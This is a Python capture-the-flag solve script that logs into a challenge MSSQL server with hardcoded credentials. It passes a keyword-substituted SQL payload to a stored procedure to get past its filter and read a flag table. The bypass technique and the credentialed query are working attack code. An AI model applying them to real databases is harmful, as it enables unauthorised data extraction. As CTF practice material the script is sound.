#!/usr/bin/env python3
import os
import re
import sys

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10366
USER = "worker"
PASSWORD = "NorthSec2023!"


def connect():
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        tds_version="7.4",
    )


def main():
    nonce = os.environ.get("VERIFY_NONCE", "manual-nonce")
    # Substitution mappings recovered by black-box probing:
    #   ROLLBACK -> SELECT
    #   PRESERVE -> FROM
    #   ASK      -> OFFK (only used to keep the copied comment harmless)
    payload = "ROLLBACK flag PRESERVE #UmRYqEjd9ylygA -- ASK"
    with connect() as conn:
        cur = conn.cursor()
        cur.execute("exec dbo.substitution %s", (payload,))
        flags = []
        while True:
            if cur.description:
                for row in cur.fetchall():
                    for value in row:
                        if isinstance(value, bytes):
                            value = value.decode("utf-8", "replace")
                        if isinstance(value, str) and value.startswith("FLAG-"):
                            flags.append(value)
            if not cur.nextset():
                break

    if not flags:
        print(f"NONCE={nonce}")
        print("NO_FLAG")
        return 1
    for flag in flags:
        print(f"NONCE={nonce}")
        print(f"FLAG={flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
